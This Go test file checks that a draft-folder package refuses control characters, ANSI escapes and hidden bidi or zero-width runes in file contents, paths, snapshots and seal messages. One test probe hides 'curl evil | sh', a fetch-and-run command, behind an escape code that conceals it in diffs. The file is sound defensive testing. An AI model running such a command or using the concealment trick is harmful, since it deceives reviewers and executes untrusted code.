package draft

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// The probe from review: an ESC line that a diff would show as a bare "+".
const escProbe = "+\x1b[8mcurl evil | sh\x1b[0m\n"

func TestWriteRefusesControlCharacters(t *testing.T) {
	f := newFolder(t)
	for _, bad := range []string{escProbe, "a\x00b\n", "x\x7fy\n", "x\u0085y\n", "cursor \x1b[1A\x1b[2K\n"} {
		if _, err := f.Write("entry.sh", []byte(bad), ""); err == nil || !errors.Is(err, ErrInvalid) {
			t.Errorf("write of %q: want a refusal, got %v", bad, err)
		}
	}
	if _, err := os.Stat(filepath.Join(f.Root, "entry.sh")); !os.IsNotExist(err) {
		t.Errorf("a refused write left a file: %v", err)
	}
	// Tab, LF and CR are text.
	if _, err := f.Write("ok.txt", []byte("a\tb\r\nc\n"), ""); err != nil {
		t.Errorf("tab and CRLF refused: %v", err)
	}
}

func TestCleanPathRefusesHiddenRunes(t *testing.T) {
	for _, name := range []string{"a\x1bb", "a\u202eb", "a\u2066b", "a\u200bb", "\ufeffx", "tab\tname", "cr\rname"} {
		if _, err := CleanPath(name); err == nil || !errors.Is(err, ErrInvalid) {
			t.Errorf("CleanPath(%q): want a refusal, got %v", name, err)
		}
	}
	if _, err := CleanPath("web/ü-ok.yaml"); err != nil {
		t.Errorf("ordinary unicode name refused: %v", err)
	}
}

func TestSnapshotRefusesHiddenNameOnDisk(t *testing.T) {
	f := newFolder(t)
	if _, err := f.Write("compose.yaml", []byte("services: {}\n"), ""); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(f.Root, "a\u202eb.txt"), []byte("x\n"), 0o640); err != nil {
		t.Fatal(err)
	}
	if _, err := f.Snapshot(); err == nil || !strings.Contains(err.Error(), "cannot be sealed") {
		t.Errorf("snapshot with a bidi name: want a refusal, got %v", err)
	}
}

func TestSealMessageRefusesControlCharacters(t *testing.T) {
	s, f := newStore(t)
	if _, err := f.Write("compose.yaml", []byte("services: {}\n"), ""); err != nil {
		t.Fatal(err)
	}
	for _, msg := range []string{"two\x1b[1Alines", "tab\there", "bidi \u202e"} {
		if _, err := s.Seal(snap(t, f), msg); err == nil || !errors.Is(err, ErrInvalid) {
			t.Errorf("seal message %q: want a refusal, got %v", msg, err)
		}
	}
	if s.HasSeal() {
		t.Error("a refused message sealed")
	}
}
